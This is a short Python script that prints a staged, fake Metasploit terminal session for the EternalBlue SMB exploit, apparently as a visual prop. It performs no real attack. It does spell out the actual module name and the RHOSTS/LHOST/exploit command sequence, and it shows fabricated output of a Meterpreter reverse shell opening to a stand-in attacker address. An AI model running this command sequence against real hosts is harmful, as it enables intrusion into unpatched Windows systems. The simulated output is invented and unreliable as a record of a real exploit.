import time
import random
from rich.console import Console

console = Console()

def get_msf_banner():
    # A simplified, less problematic banner
    return """
[bold]       =[ metasploit v6.3.37-dev-                         ]
=[                       ]
=[     From the darkest code, the brightest minds shine.     ]
=[                       ]
[/bold]
"""

def simulate_metasploit():
    """Simulates a Metasploit exploit sequence."""
    rhost = f"10.10.11.{random.randint(100, 254)}"
    lhost = f"10.10.14.{random.randint(2, 254)}"
    
    console.print(get_msf_banner())
    time.sleep(0.5)
    console.print("msf6 > ", end="")
    time.sleep(1.5)
    console.print("[bold]use exploit/windows/smb/ms17_010_eternalblue[/bold]")
    time.sleep(0.2)
    console.print("[*] Using configured payload windows/x64/meterpreter/reverse_tcp")
    
    console.print("msf6 exploit(windows/smb/ms17_010_eternalblue) > ", end="")
    time.sleep(2)
    console.print(f"[bold]set RHOSTS {rhost}[/bold]")
    console.print(f"RHOSTS => {rhost}")

    console.print("msf6 exploit(windows/smb/ms17_010_eternalblue) > ", end="")
    time.sleep(1)
    console.print(f"[bold]set LHOST {lhost}[/bold]")
    console.print(f"LHOST => {lhost}")

    console.print("msf6 exploit(windows/smb/ms17_010_eternalblue) > ", end="")
    time.sleep(2.5)
    console.print("[bold]exploit[/bold]\n")
    time.sleep(1)

    console.print(f"[*] Started reverse TCP handler on {lhost}:4444")
    time.sleep(1.5)
    console.print(f"[*] {rhost}:445 - Connecting to target for exploitation.")
    time.sleep(1)
    console.print(f"[+] {rhost}:445 - Connection established for exploitation.")
    time.sleep(1)
    console.print(f"[+] {rhost}:445 - Target OS is Windows 7 Professional 7601 Service Pack 1")
    time.sleep(0.5)
    console.print(f"[*] {rhost}:445 - Sending egg to {rhost} (90 bytes)")
    time.sleep(1)
    console.print(f"[+] {rhost}:445 - =-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=")
    time.sleep(0.1)
    console.print(f"[+] {rhost}:445 - =-=-=-=-=-=-=-=-[bold green]WIN[/bold green]=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=")
    time.sleep(0.1)
    console.print(f"[*] {rhost}:445 - Sending stage (200774 bytes) to {rhost}")
    time.sleep(2)
    
    session_port = random.randint(49152, 65535)
    console.print(f"[+] [bold green]Meterpreter session 1 opened[/bold green] ({lhost}:4444 -> {rhost}:{session_port}) at 2025-11-17 10:20:00 -0500\n")
    time.sleep(1)
    console.print("meterpreter > ", end="")
    # Simulation ends here, the "user" would be typing commands.    
if __name__ == "__main__":
    simulate_metasploit()
